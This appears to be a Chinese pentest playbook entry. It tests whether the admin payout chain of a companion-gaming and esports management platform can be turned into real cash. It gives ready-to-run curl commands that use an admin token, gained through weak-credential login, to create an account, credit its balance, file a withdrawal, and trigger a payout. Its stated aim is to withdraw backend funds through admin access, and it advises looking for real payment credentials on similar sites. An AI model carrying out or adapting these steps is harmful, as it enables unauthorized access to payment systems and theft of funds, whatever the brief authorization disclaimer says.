# 后台资金下发链是否为「真实可落袋」的判定（以自研陪玩/电竞管理系统为例）

## 一句话结论
该类系统常见为训练/仿真环境：**后台写权限真实（建号/加款/发起提现/审批打款全部 200），但支付层是模拟实现——"打款"只翻转 withdrawal 状态并自造流水号，不产生任何真实资金转移。资金面判定为「不可落袋」。**

## 前置条件
- 已拿到 admin/超管会话（Bearer token；本站弱凭据命中方式见关联条目）。无有效会话时先按登录口 /api/auth/login 打弱凭据。
- 全部操作只用**自建测试陪玩/测试提现单**，不碰真实用户与真实余额；先取得授权。

## 复现步骤（自有权闭环，便于安全取证）
```bash
T=https://TARGET
H='Authorization: Bearer <ADMIN_TOKEN>'
# 1) 建一个完全自有的测试账号（自设口令，可验登录）
curl -sk --noproxy '*' -H "$H" -H 'Content-Type: application/json' -X POST $T/api/companions \
 -d '{"nickname":"QAtest_probe","gender":"女","initial_password":"QaTest2026!","skilled_games":"三角洲行动","delta_level":"金牌"}'
# 2) 给它可提现钱包加款（写入自家可控余额）
curl -sk --noproxy '*' -H "$H" -H 'Content-Type: application/json' -X POST $T/api/reward-fines \
 -d '{"companion_id":6,"kind":"reward","amount":50,"reason":"QA self-owned test"}'
# 3) 代其发起提现，收款账号故意填一个根本不存在的假账号
curl -sk --noproxy '*' -H "$H" -H 'Content-Type: application/json' -X POST $T/api/withdrawals \
 -d '{"companion_id":6,"amount":50,"channel":"微信零钱","account_no":"QA_SELF_TEST_ACCT","account_name":"QA自测","remark":"QA self-owned payout test"}'
# 4) 触发后台"财务打款"，观察是否对假账号也照单全收
curl -sk --noproxy '*' -H "$H" -H 'Content-Type: application/json' -X POST $T/api/wxpay/transfer -d '{"id":3}'
```

## 判据（出现即判定「模拟支付 / 不可落袋」）
1. **假账号也能打款成功**：`account_no=QA_SELF_TEST_ACCT`（完全不存在、格式非法）仍返回 `{"ok":true,"message":"✅ 打款成功（流水号 WXPAY...）","status":"approved"}`，withdrawal 被置 approved + paid_at。
2. **流水号为自生成**：形如 `WXPAY<yyyymmddHHMMSS><序号>`，与真实微信商户转账单号规则不符、可随请求即时生成。
3. **前端无商户凭据**：bundle grep 不到 `mchid/appid/apiKey/apiv3key/商户密钥`；无 `/api/pay/config` 之类支付配置端点。
4. **webhook 无真实投递**：播报/通知接口对任何事件都返回 `status="自动播报已记录"`，无第三方商家回调形迹。
反证方向：若对假账号返回"账号不存在/校验失败/银行退票"，且流水号来自真实第三方下单接口返回，才可能是真实下发通道。

## 口径与定级
- 后台"admin 最高权限 + 完整业务写能力"成立（建号/加款/发起提现/审批打款均可闭环）——这是真实现象，可单独取证。
- 但"调用管理员权限提现后台资产"这一**资金落袋目标判否**：无真实资金转移。严重度为 medium（越权写操作真实存在，但不构成真实资金损失面）。
- 后续若要对同类站做真实可落袋验证，必须找到带**真实第三方支付凭据**（可下单/可查单）或**可返回真实商户回执**的端点，而非仅状态翻转接口。

## 失败/误判常见原因
- 只看到"✅打款成功"回显就据此判断"能提现"——这是最大的误判点，务必用假账号做负控。
- 只读 withdrawal.status=paid_at 就认定到账——状态字段由后台自行写入，不代表第三方资金流。
- 代理环境 DNS 被 fake-ip 劫持导致打到 SPA 外壳：加 `--noproxy '*'` 直连。
